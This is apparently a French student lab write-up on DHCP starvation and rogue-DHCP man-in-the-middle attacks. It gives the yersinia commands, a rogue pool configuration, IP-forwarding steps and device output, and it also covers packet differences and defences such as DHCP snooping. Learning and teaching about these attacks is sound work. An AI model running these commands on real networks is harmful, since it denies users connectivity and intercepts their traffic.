## Schéma du réseau

<img width="868" height="524" alt="20250925_11h11m32s_grim" src="https://github.com/user-attachments/assets/412c1ccf-f568-48fb-9fe3-d2a8c8e75bd7" />

## Fonctionnement

Le DHCP Flooding consiste en l'envoi d'un grand nombre de requêtes DHCP DISCOVER, afin qu'un ou plusieurs serveurs DHCP se retrouvent dans l'obligation de proposer l'intégralité de leur pool d'adresses, et donc de ne plus pouvoir répondre aux requêtes légitimes provenant de réels utilisateurs, les privant de connectivité. Par ailleurs, il est également possible de mettre en place un serveur DHCP malveillant (dit rogue), disposant d'un pool dont la passerelle par défaut est l'adresse IP de l'attaquant (dans ce cas-ci, RED-01). Un utilisateur qui enverra un DISCOVER recevra donc une OFFER provenant du serveur rogue, et enverra donc son trafic directement vers l'attaquant.

## Questions

> 1. Vérifiez la connectivité de RED-01.

```
root@RED-01:~# ping linux.org
PING linux.org (104.26.15.72) 56(84) bytes of data.
64 bytes from 104.26.15.72: icmp_seq=2 ttl=56 time=46.6 ms
64 bytes from 104.26.15.72: icmp_seq=3 ttl=56 time=44.7 ms
64 bytes from 104.26.15.72: icmp_seq=4 ttl=56 time=52.4 ms
64 bytes from 104.26.15.72: icmp_seq=5 ttl=56 time=41.0 ms
```

> 2. Affichez les réservations DHCP en cours avec la commande show ip dhcp binding.

```
RT-01#sh ip dhcp binding
Bindings from all pools not associated with VRF:
IP address          Client-ID/	 	    Lease expiration        Type
		    Hardware address/
		    User name
```

> 3. En utilisant yersinia (via le mode DHCP) réalisez une attaque de type DHCP Starvation.

Après avoir consulté la man page de `yersinia`, nous sélectionnons l'attaque correspondante, à savoir celle d'ID 1, qui enverra des requêtes DISCOVER, afin d'épuiser le pool d'adresses de RT-01.

```
root@RED-01:~# yersinia dhcp -attack 1 -interface eth0
<*> Starting DOS attack sending DISCOVER packet...
<*> Press any key to stop the attack <*>
```

Après avoir rapidement terminé le processus `yersinia` puis patienté une minute, nous pouvons observer que toutes les adresses du pool du serveur DHCP de RT-01 ont été attribuées : 

```
RT-01#sh ip dhcp binding
Bindings from all pools not associated with VRF:
IP address          Client-ID/	 	    Lease expiration        Type
		    Hardware address/
		    User name
10.1.0.51           bf0f.d43c.b9d5          Mar 01 2002 12:13 AM    Automatic
10.1.0.52           a005.f752.ed5a          Mar 01 2002 12:13 AM    Automatic
10.1.0.53           aa02.623c.fdb6          Mar 01 2002 12:13 AM    Automatic
10.1.0.54           5830.5327.cdb0          Mar 01 2002 12:13 AM    Automatic
10.1.0.55           90df.5844.4506          Mar 01 2002 12:13 AM    Automatic
...
10.1.0.95           e9a5.aa79.250e          Mar 01 2002 12:15 AM    Automatic
10.1.0.96           ec53.bb23.dbab          Mar 01 2002 12:15 AM    Automatic
10.1.0.97           280c.0860.23fe          Mar 01 2002 12:15 AM    Automatic
10.1.0.98           cbc4.2435.36fb          Mar 01 2002 12:15 AM    Automatic
10.1.0.99           9fbd.b202.de48          Mar 01 2002 12:15 AM    Automatic
```

> 4. Que pouvez-vous déduire de l'historique de l'usage processeur et d'une capture Wireshark ?

Pendant l'exécution de l'attaque, l'utilisation du processeur est passée d'environ 1% à plus de 60%. La capture Wireshark nous confirme que l'attaque est extrêmement intensive, avec plus de 1000 paquets émis par seconde.

> 5. Quel type de requête DHCP est utilisée ? Pourquoi ?

Les requêtes envoyées sont de type DISCOVER. Ils permettent de simuler un grand nombre de machines désirant obtenir une adresse IP, et ainsi d'épuiser le pool DHCP de RT-01, afin d'initialiser notre propre serveur DHCP malveillant sur le réseau.

<img width="981" height="256" alt="20250924_18h12m43s_grim" src="https://github.com/user-attachments/assets/c2d01613-0a56-4519-ada0-9bab71186c9b" />

> 6. Qu'est-ce qui différencie un paquet légitime d'un autre ?

Paquet malveillant (`yersinia`)            |  Paquet légitime (réel client)
:-------------------------:|:-------------------------:
<img width="454" height="327" alt="20250925_09h36m58s_grim" src="https://github.com/user-attachments/assets/f3a1d7e4-9b47-4a68-a940-bdcb3e9b100e" /> | <img width="522" height="647" alt="20250925_09h25m16s_grim" src="https://github.com/user-attachments/assets/76c9b212-f0ce-4f70-b5e5-44297094ea40" />

Plusieurs détails différencient les deux paquets. Le paquet légitime est envoyé en unicast, alors que le malveillant est un broadcast (logique si l'on veut drainer un maximum de serveurs DHCP). Le paquet légitime spécifie également beaucoup plus d'options, comme par exemple la liste des paramètres (Parameter Request List), le hostname, les identifiants du vendeur et du client, ...

> 7. Quel type d'attaque est réalisé ici ?

Le processus de drainer le pool DHCP du routeur empêche le réseau de fonctionner correctement, dans ce cas-ci, d'attribuer des adresses IP à de nouveaux clients. Il s'agit donc d'un déni de service (DoS).

> 8. Redémarrez IT-01. Que se passe-t-il ?

Puisque RT-01 n'a plus d'adresses à assigner, IT-01 ne peut plus acquérir d'adresse, et a donc perdu sa connectivité.

```
root@IT-01:~# ifconfig eth0
eth0      Link encap:Ethernet  HWaddr 02:42:32:bb:44:00
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:138 errors:0 dropped:0 overruns:0 frame:0
          TX packets:156 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:1000
          RX bytes:14620 (14.6 KB)  TX bytes:52596 (52.5 KB)
```

> 9. Comment se protéger ?

Le DHCP snooping peut être activé sur le switch via le `port-security`, et permet de réduire l'impact de cette attaque. Il inspectera les paquets DHCP et sera en mesure de dropper ceux qu'il considère malveillants (notamment sur base du débit).

> 10. Que se passe-t-il lorsque plusieurs serveurs DHCP sont présents dans un même sous-réseau ?

Il répondent tous aux DHCP DISCOVER, mais le client ne répondra qu'à une seule DHCP OFFER. De ce fait, il ne recevra alors qu'une seule adresse IP, même si plusieurs serveurs lui ont envoyé une OFFER.

> 11. Vérifiez la configuration du serveur ROGUE-01 afin que RED-01 intercepte le trafic.

```
RT-01#sh run
...
ip dhcp excluded-address 10.1.0.1 10.1.0.100
ip dhcp excluded-address 10.1.0.151 10.1.0.254
!
ip dhcp pool rogue
   network 10.1.0.0 255.255.255.0
   default-router 10.1.0.100
   dns-server 1.1.1.1
...
```

> 12. Démarrer le serveur ROGUE-01


> 13. Redémarrez IT-01. Que se passe-t-il ? IT-01 a-t-il accès à Internet ? Pourquoi ?

Si RED-01 avait toujours l'IP forward activé, nous pouvons le désactiver avec `sysctl -w net.ipv4.ip_forward=0`. Une fois IT-01 redémarré, nous remarquons qu'il possède une adresse IP reçue du pool de ROGUE-01 : 

```
root@IT-01:~# ifconfig eth0
eth0      Link encap:Ethernet  HWaddr 02:42:32:bb:44:00
          inet addr:10.1.0.101  Bcast:0.0.0.0  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:38 errors:0 dropped:0 overruns:0 frame:0
          TX packets:8 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:1000
          RX bytes:6402 (6.4 KB)  TX bytes:1980 (1.9 KB)
```

Étant donné que la passerelle par défaut est RED-01, et que ce dernier ne transmet pas le trafic IP, il est évident que la connectivité d'IT-01 n'est plus assurée : 

```
root@IT-01:~# ping linux.org
^C
```

Rien n'est observable dans la console car RED-01 absorbe le trafic et ne renvoie pas de réponse.

> 14. Activez "IP forwarding" sur RED-01.

```
root@RED-01:~# sysctl -w net.ipv4.ip_forward=1
net.ipv4.ip_forward = 1
```

> 15. Quelle est l'utilité des différentes options de Yersinia (concernant l'attaque DHCP) ?

```
root@RED-01:~# yersinia dhcp -h
Usage: yersinia dhcp [-h -M] [-attack id] [-source arg] [-dest arg] [-ipsource arg] [-ipdest arg] [-sport arg] [-dport arg] [-opcode arg] [-htype arg] [-hlen arg] [-hops arg] [-xid arg] [-secs arg] [-flags arg] [-ci arg] [-yi arg] [-si arg] [-gi arg] [-ch arg] [-interface arg] 
           -h    This help screen.
           -M    Disable MAC address spoofing.
```

- `-attack` : identifiant de l'attaque (0: RAW, 1: DISCOVER, 2: serveur rogue, 3: RELEASE)
- `-source` : MAC source
- `-dest` : MAC de destination
- `-ipsource` : IP source
- `-ipdest` : IP de destination
- `-sport` : port UDP source
- `-dport` : port UDP de destination
- `-opcode` : code d'opération BOOTP (1: BOOTREQUEST, 2: BOOTREPLY)
- `-htype` : type de hardware (1: Ethernet)
- `-hlen` : longueur de l'adresse hardware (MAC Ethernet: 6)
- `-hops` : Nombre de sauts traversés par le paquet
- `-xid` : identifiant de la transaction DHCP
- `-secs` : secondes écoulées depuis le début de la recherche DHCP
- `-flags` : éventuels flags du protocole DHCP
- `-interface` : interface utilisée pour l'émission de paquets

> 16. Capturez du trafic provenant de IT-01 depuis RED-01.

```
root@IT-01:~# ping linux.org
PING linux.org (104.26.15.72) 56(84) bytes of data.
From 10.1.0.100: icmp_seq=2 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.15.72: icmp_seq=2 ttl=55 time=61.4 ms
From 10.1.0.100: icmp_seq=3 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.15.72: icmp_seq=3 ttl=55 time=41.9 ms
From 10.1.0.100: icmp_seq=4 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.15.72: icmp_seq=4 ttl=55 time=60.8 ms
From 10.1.0.100: icmp_seq=5 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.15.72: icmp_seq=5 ttl=55 time=30.7 ms
```

<img width="1193" height="299" alt="20250925_14h43m10s_grim" src="https://github.com/user-attachments/assets/ab919693-c706-46da-b794-7dc89825c6bb" />

> 17. Quelles sont les limitations de cette technique ?

Une limite que cette attaque peut rencontrer est le fait que RED-01 n'intercepte que le trafic provenant d'IT-01, et pas les réponses de la passerelle. De plus, si un client possède déjà une adresse IP chez le serveur DHCP légitime, il pourra renouveler l'emprunt de son adresse en unicast vers RT-01. Pour que l'attaque fonctionne, il est nécessaire que le client n'ait pas d'adresse réservée au préalable et qu'il envoie un broadcast vers tous les serveurs DHCP.

> 18. Quel type d'attaque est réalisé ici ?

Puisque tout le trafic d'IT-01 est intercepté par RED-01 car il est sa passerelle par défaut, il s'agit d'une attaque Man In The Middle. Le trafic retour sera également adressé à RED-01, qui, aux yeux de RT-01, est la source du trafic.

> 19. Comment se protéger ?

Encore une fois, le DHCP snooping et la `port-security` sont une bonne réponse à l'installation d'un serveur rogue DHCP. Il est possible de spécifier explicitement les ports autorisés à transmettre des offres d'adresses par DHCP.